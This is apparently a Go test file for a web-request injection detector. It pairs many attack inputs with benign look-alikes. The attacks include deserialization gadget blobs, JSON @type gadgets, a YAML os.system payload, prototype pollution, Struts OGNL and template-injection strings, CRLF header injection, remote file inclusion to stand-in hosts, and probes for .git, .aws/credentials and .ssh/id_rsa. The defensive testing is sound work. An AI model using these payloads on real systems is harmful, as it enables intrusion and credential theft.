package injection

import (
	"encoding/base64"
	"encoding/json"
	"net/url"
	"strings"
	"testing"

	"github.com/rs/zerolog"

	"github.com/1sec-project/1sec/internal/core"
)

// ask gives the groups that a request with this field sets off.
func ask(t *testing.T, s *Shield, field, value string) (groups []string) {
	t.Helper()
	e := core.NewSecurityEvent("gateway", "http_request", core.SeverityInfo, "request")
	e.Source, e.SourceIP = "gateway", "93.184.20.9"
	e.Details = map[string]any{"method": "POST", "path": "/a"}
	switch name, header, _ := strings.Cut(field, " "); name {
	case "header":
		e.Details["headers"] = map[string]any{header: value}
	case "form":
		e.Details["headers"], e.Details["body"] = map[string]any{"Content-Type": "application/x-www-form-urlencoded"}, header+"="+url.QueryEscape(value)
	case "json":
		e.Details["headers"], e.Details["body"] = map[string]any{"Content-Type": "application/json"}, value
	default:
		e.Details[field] = value
	}
	s.inspect(e, func(f finding) {
		for _, d := range f.hits {
			groups = append(groups, d.Category+"/"+d.PatternName)
		}
	})
	return groups
}

func b64(text string) string { return base64.StdEncoding.EncodeToString([]byte(text)) }

func quoted(text string) string { q, _ := json.Marshal(text); return string(q) }

const javaHead = "\xac\xed\x00\x05sr\x00"

// Every family: attacks as they are written down in public reports, and next to
// them ordinary texts that use the same words or signs.
func TestMoreFamilies(t *testing.T) {
	s := startedShield(t)
	java := b64(javaHead + "\x32sun.reflect.annotation.AnnotationInvocationHandler\x55\xca\xf5\x0f\x15\xcb\x7e\xa5\x02\x00\x02L\x00")
	dotnet := b64("\x00\x01\x00\x00\x00\xff\xff\xff\xff\x01\x00\x00\x00\x00\x00\x00\x00\x0c\x02\x00\x00\x00ISystem, Version=4.0.0.0, Culture=neutral")
	ruby := b64("\x04\x08[\x08c\x15Gem::SpecFetcherc\x13Gem::InstallerU:\x15Gem::Requirement[\x06o:\x1cGem::Package::TarReader\x06")
	type try struct{ field, value string }
	for group, attacks := range map[string][]try{
		"deser": {
			{"form data", java}, {"header Cookie", "rememberMe=" + java}, {"json", `{"state":"` + java + `"}`}, {"query", "o=" + url.QueryEscape(java)},
			{"header Cookie", "a=" + b64(javaHead+"\x12com.shop.Selection\x01\x02\x03\x04\x05\x06\x07\x08\x02\x00\x01L\x00\x01xt\x00\x35Lorg/apache/commons/collections/functors/InvokerTransformer;")},
			{"header Cookie", "a=" + b64(javaHead+"\x12com.shop.Selection"+strings.Repeat("x", 7_000))}, {"form x", b64(javaHead + "\x07Exploit\x01\x02\x03\x04\x05\x06\x07\x08")},
			{"body", b64(javaHead + "\x11java.util.HashMap\x05\x07\xda\xc1\xc3\x16\x60\xd1\x03\x00\x02F\x00\x0aloadFactor")},
			{"form javax.faces.ViewState", b64(javaHead + "\x34org.apache.commons.collections.keyvalue.TiedMapEntry\x8a\xad")},
			{"form x", "aced0005737200116a6176612e7574696c2e48617368536574ba44859596b8b7340300"},
			{"form data", dotnet}, {"header Cookie", "session=" + url.QueryEscape(dotnet)}, {"form data", ruby},
			{"json", `{"a":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"x","autoCommit":true}}`},
			{"json", `{"@type":"java.net.Inet4Address","val":"x.example"}`},
			{"json", `{"@type" : "Lorg.apache.ibatis.datasource.jndi.JndiDataSourceFactory;"}`},
			{"json", `["ch.qos.logback.core.db.DriverManagerConnectionSource",{"url":"x"}]`},
			{"json", "[\n \"com.sun.rowset.JdbcRowSetImpl\"\n, {}]"},
			{"json", `{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start"}`},
			{"json", `{"@class":"org.springframework.context.support.ClassPathXmlApplicationContext","x":1}`},
			{"form yaml", "!!python/object/apply:os.system ['id']"}, {"form yaml", "a: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[]]]"},
			{"form yaml", "--- !ruby/object:Gem::Installer\ni: x"}, {"form yaml", "!!python/name:subprocess.Popen"}, {"form yaml", "a: !<tag:yaml.org,2002:python/object/new:type>"},
		},
		"proto": {
			{"query", "__proto__[admin]=1"}, {"query", "a=1&__proto__.role=admin"}, {"query", "x[__proto__][shell]=/bin/sh"}, {"query", "constructor[prototype][a]=b"},
			{"json", `{"name":"x","__proto__":{"isAdmin":true}}`}, {"json", `{"constructor":{"prototype":{"a":1}}}`}, {"query", "%5F%5Fproto%5F%5F[x]=1"},
			{"body", "user=x&__proto__%5Badmin%5D=1"},
		},
		"template": {
			{"query", "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"}, {"body", "a=1&class.module.classLoader.DefaultAssertionStatus=x"},
			{"query", "class['module']['classLoader'].x=1"}, {"query", "class.classLoader.jarPath=x"}, {"query", "x=1&Class.Module.ClassLoader.a=1"},
			{"header Content-Type", "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}"},
			{"path", "/${(#a=@org.apache.commons.io.IOUtils@toString(x)).(x)}/index.action"}, {"path", "/%24%7B%28%23a%3D1%29%7D/x.action"},
			{"form name", "%{#_memberAccess['allowStaticMethodAccess']=true}"}, {"form id", "%{(#context['x'].addHeader('a',1))}"},
			{"query", "redirect:${#context.get('x')}"}, {"form q", "#_memberAccess=@ognl.OgnlContext@DEFAULT"},
			{"form q", "{{7*7}}"}, {"form q", "{{7*'7'}}"}, {"query", "q=${7*7}"}, {"form q", "<%= 7 * 7 %>"}, {"form q", "#{7*7}"}, {"form q", "abc{{1337*1337}}xyz"},
			{"form q", "#set($x=$class.inspect('java.lang.Runtime'))"}, {"form q", `#set($e="e")$e.getClass().forName("x")`},
			{"form q", "<%= system('id') %>"}, {"form q", "<%= File.open('/a').read %>"}, {"form q", "<% exec(`id`) %>"}, {"form q", "{php}echo 1;{/php}"}, {"form q", "{$smarty.version}"}, {"form q", "{system('id')}"},
			{"form q", `<esi:include src="http://x.example/a"/>`}, {"form q", "x<esi:vars>$(HTTP_COOKIE)</esi:vars>"}, {"query", "q=%3Cesi:include+src=http://x/%3E"},
			{"form q", `<esi:debug/>`}, {"form q", `<esi:inline name="/a.html" fetchable="yes">x</esi:inline>`},
		},
		"header": {
			{"query", "next=/a%0d%0aSet-Cookie:%20sid=1"}, {"query", "u=%0aLocation:%20https://x.example/"}, {"path", "/a%0D%0AContent-Length:%200%0D%0A%0D%0A"},
			{"path", "/%E5%98%8D%E5%98%8ASet-Cookie:a=1"}, {"query", "x=%250d%250aSet-Cookie:a=b"}, {"query", "l=en%0d%0aX-XSS-Protection:0"}, {"query", "l=en%0d%0a%0d%0aHTTP/1.1%20200%20OK"},
		},
		"include": {
			{"query", "file=http://x.example/shell.txt?"}, {"query", "include=http://x.example/a"}, {"query", "template=ftp://x.example/r57.txt??"}, {"query", "mosConfig_absolute_path=http://x.example/a.gif?"},
			{"query", "a=1&phpbb_root_path=https://x.example/"}, {"query", "theme=//x.example/c99.php?"}, {"query", "_SERVER[DOCUMENT_ROOT]=http://x.example/a"},
			{"query", "-d+allow_url_include=1+-d+auto_prepend_file=php://input"}, {"query", "%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"},
			{"path", "/index.php?%ADd+cgi.force_redirect%3d0"}, {"path", "/cgi-bin/php?-d+disable_functions%3D"}, {"query", "-d+open_basedir=none"},
		},
		"path": {
			{"path", "/app/..;/manager/html"}, {"path", "/..;/..;/admin"}, {"path", "/a/..%3B/b"}, {"path", "/a/..;x=1/b"}, {"path", "/%2e%2e;/b"},
			{"path", "/.git/HEAD"}, {"path", "/shop/.git/index"}, {"path", "/.svn/entries"}, {"path", "/.svn/wc.db"}, {"path", "/.git/logs/HEAD"}, {"path", "/.aws/credentials"}, {"path", "/.ssh/id_rsa"}, {"path", "/.hg/store/"}, {"path", "/.DS_Store"},
		},
	} {
		for _, a := range attacks {
			if got := strings.Join(ask(t, s, a.field, a.value), " "); !strings.Contains(" "+got, " "+group+"/") {
				t.Errorf("%s missed in %s: %.150q (%s)", group, a.field, a.value, got)
			}
		}
	}
}

func TestOrdinaryTextsNextToTheFamilies(t *testing.T) {
	s := startedShield(t)
	type try struct{ field, value string }
	for _, a := range []try{
		// Packed data that is no program object.
		{"form photo", b64(strings.Repeat("\x89PNG\r\n\x1a\n random picture ", 40))}, {"form key", "x8rO0ABm2kfLrO0ABzz91=="}, {"form key", "BAhaHaThatIsFunny"}, {"form id", "AAEAAAD1"},
		{"form javax.faces.ViewState", b64(javaHead + "\x2fjavax.faces.component.UIViewRoot$TreeStructure\x11java.util.HashMap")},
		{"header Cookie", "_shop_session=" + b64("\x04\x08{\x07I\"\x0fsession_id\x06:\x06ETI\"%4f2b") + "--5d2f4b8c1e7a90d3c6b5a4f3e2d1c0b9a8f7e6d5"}, {"form hash", "aced0005"}, {"form hash", "3faced0005b2c4d6e8"},
		{"header Cookie", "app.session=" + b64("\x04\x08{\x07I\"\x0fsession_id\x06:\x06ETo:\x1dRack::Session::SessionId\x06:\x0f@public_idI\"E519ff69472d113a13236a739be76f55351e771164cf1a27f6f6cb57e49510d20\x06;\x00F") + "--454c730a35447cace0f7d8ff29da6468fe363883"},
		{"header Cookie", "a=1; FeatureContext=" + b64(javaHead+"\x12com.shop.Selection\x01\x02\x03\x04\x05\x06\x07\x08\x02\x00\x01I\x00\x01n")},
		{"json", `{"sensor_data":"2;0;${(9[!e/c+Tt#~ndiY<KUT0Vi$2H9~O|2n7J*9vD3Y7;fW/XIC[g+ru$ZVj9k5a_Y*)&@H@w"}`}, {"json", "{\"sensor_data\":\"2;0;x<%`Wa$+hfvgb!6~w?LG!g1k1+)eJC\"}"},
		{"form csrf", "AAEAAAD" + strings.Repeat("Qm9", 12)}, {"form token", b64("just a long ordinary text about rubies and gems")},
		// Names of types.
		{"json", `{"@context":"https://schema.org","@type":"Product","name":"Chair"}`}, {"json", `{"@type":"type.googleapis.com/google.rpc.ErrorInfo"}`}, {"json", `{"@type":["Organization","Brand"]}`},

		{"json", `{"@class":"com.shop.order.Order","id":1}`}, {"json", `{"@type":"com.shop.order.Order"}`}, {"json", `{"class":"java.lang.String"}`}, {"json", `["java.util.ArrayList",[1,2]]`}, {"json", `{"@class":"java.util.HashMap"}`},
		{"form text", "The @type com.sun.x is old"}, {"form yaml", "a: !!str 5\nb: !!int 7\nc: !Ref Bucket\nd: !Sub x"}, {"form text", "Wow!! java is great!! python too"}, {"form yaml", "a: !!binary aGVsbG8="},
		// Words of JavaScript.
		{"form text", "In JavaScript, obj.__proto__ points to the prototype of its constructor."}, {"form text", "Write a.__proto__.b = 1 and see what happens"}, {"json", `{"text":"{\"__proto__\": {\"a\": 1}} is dangerous"}`},
		{"query", "q=__proto__"}, {"query", "q=constructor.prototype+explained"}, {"json", `{"constructor":"McLaren","driver":"Lando"}`}, {"query", "proto=https&constructor=ferrari"}, {"json", `{"prototype":{"stage":2}}`},
		{"form text", "constructor[prototype] is a strange thing, and a=b"}, {"query", "class=B&module=7"},
		// Java, Groovy and templates.
		{"query", "class=economy&classLoader=2"}, {"form text", "Use this.class.classLoader to load the file"}, {"form text", "Our module class is at 7"}, {"query", "class.name=x"}, {"query", "class[]=a&class[]=b"},
		{"form pattern", "%{COMBINEDAPACHELOG}"}, {"form pattern", "%{IP:client} %{WORD:method}"}, {"form text", "Hello ${name}, your order ${order.id} is ready"}, {"form text", "Color: ${#fff}"}, {"form sh", "for i in ${#list[@]}; do echo $i; done"},
		{"form tpl", "${#dates.format(order.date, 'dd.MM.yyyy')}"}, {"form tpl", "{{ user.name }} has {{ count }} items"}, {"form tpl", "{{#each items}}{{this}}{{/each}}"}, {"form text", "In Vue you can write {{ 1 + 1 }} and it shows 2"},
		{"form tpl", "#set($name = $lead.FirstName)Hi $name"}, {"form tpl", "#if($a)x#end"}, {"form tpl", "<%= f.label :name %>"}, {"form tpl", "<%= link_to 'Home', root_path %>"}, {"form text", "2 * 3 = 6 and {3, 4}"}, {"form text", "Set {system} to 1"},
		{"form css", "a{color:red} b{width:calc(7*7px)}"}, {"form text", "The ESI standard has an include tag"}, {"form xml", "<esi:result>ok</esi:result>"}, {"form text", "#{name} is a Ruby string"}, {"form text", "Price: ${7} or ${7.50}"},
		// Texts with lines.
		{"form message", "Location: Berlin\r\nDate: Monday\r\nContent: nothing"}, {"query", "note=First%20line%0aLocation:%20Berlin"}, {"query", "note=a%0d%0ab%0d%0ac"}, {"query", "q=Set-Cookie:+what+is+it"}, {"query", "address=Main%20St%201%0A12345%20Berlin"},
		{"form dump", "HTTP/1.1 200 OK\r\nSet-Cookie: a=1\r\nContent-Length: 5"}, {"query", "note=x%0aReference:%207"}, {"path", "/a%20b/c"}, {"query", "text=Refresh:%20press%20F5"}, {"query", "vcard=BEGIN%0d%0aTEL:5"},
		// Addresses in parameters.
		{"query", "url=https://shop.example/index.php"}, {"query", "page=https://shop.example/a.php?"}, {"query", "redirect_uri=https://app.example/callback"}, {"query", "file=report.txt"}, {"query", "document=https://cdn.example/manual.txt"}, {"query", "image=https://cdn.example/a.jpg?"},
		{"query", "template=newsletter"}, {"query", "path=https://shop.example/cart.php&ref=1"}, {"query", "includes=author,comments"}, {"query", "include=author"}, {"query", "theme=dark"}, {"query", "config=https://cdn.example/config.json"}, {"query", "lang=de&file=a.php"},
		{"query", "q=what+does+allow_url_include=1+do"}, {"form text", "Run php -d memory_limit=-1 composer install"}, {"query", "-d"}, {"query", "d=allow"}, {"form text", "php -d allow_url_include=0 is the safe default"},
		// Pages.
		{"path", "/app;jsessionid=AB12/cart"}, {"path", "/a/b;v=1.2/c"}, {"path", "/repo.git/info/refs?service=git-upload-pack"}, {"path", "/.well-known/security.txt"}, {"path", "/docs/git/config"}, {"path", "/blog/what-is-.git-HEAD"}, {"path", "/tree/main/.github/workflows"},
		{"path", "/blob/main/.gitignore"}, {"path", "/a/...;/b"}, {"path", "/search/svn/entries"},
		{"header Content-Type", "multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW"}, {"header Content-Type", "application/json; charset=utf-8"}, {"header Content-Type", `multipart/related; type="text/xml"; boundary="a'()+_,-./:=?b"`},
	} {
		if got := ask(t, s, a.field, a.value); len(got) != 0 {
			t.Errorf("%s %.120q: %v", a.field, a.value, got)
		}
	}
	// An older rule for databases takes $type for an operator, so only the new ones are asked.
	for _, value := range []string{`{"$type":"Shop.Orders.Order, Shop.Orders","id":1}`, `{"$type":"System.Collections.Generic.List` + "`1" + `[[System.String, mscorlib]], mscorlib","$values":[]}`} {
		families(value, "body", func(p Pattern) { t.Errorf("%s: %s", value, p.Name) })
	}
}

func TestHiddenFolderThatIsNotThere(t *testing.T) {
	for status, want := range map[string]core.Severity{"200": core.SeverityMedium, "": core.SeverityMedium, "404": core.SeverityLow} {
		alerts := core.NewAlertPipeline(zerolog.Nop(), 10)
		s := startedShieldWithPipeline(t, alerts)
		e := core.NewSecurityEvent("web", "http_request", core.SeverityInfo, "request")
		e.SourceIP, e.Details = "93.184.20.9", map[string]any{"method": "GET", "path": "/.git/HEAD", "status_code": status}
		_ = s.HandleEvent(e)
		if got := alerts.GetAlerts(core.SeverityInfo, 10); len(got) != 1 || got[0].Severity != want {
			t.Errorf("status %q: %+v", status, got)
		}
	}
}

func TestGatewayDetourIsNamed(t *testing.T) {
	for path, want := range map[string]bool{"/vpn/../vpns/cfg/smb.conf": true, "/static/../../../etc/passwd": false} {
		alerts := core.NewAlertPipeline(zerolog.Nop(), 10)
		s := startedShieldWithPipeline(t, alerts)
		e := core.NewSecurityEvent("web", "http_request", core.SeverityInfo, "request")
		e.SourceIP, e.Details = "93.184.20.9", map[string]any{"method": "GET", "path": path, "status_code": "200"}
		_ = s.HandleEvent(e)
		if got := alerts.GetAlerts(core.SeverityInfo, 10); len(got) != 1 || strings.Contains(got[0].Description, "CVE-2019-19781") != want {
			t.Errorf("%s: %+v", path, got)
		}
	}
}
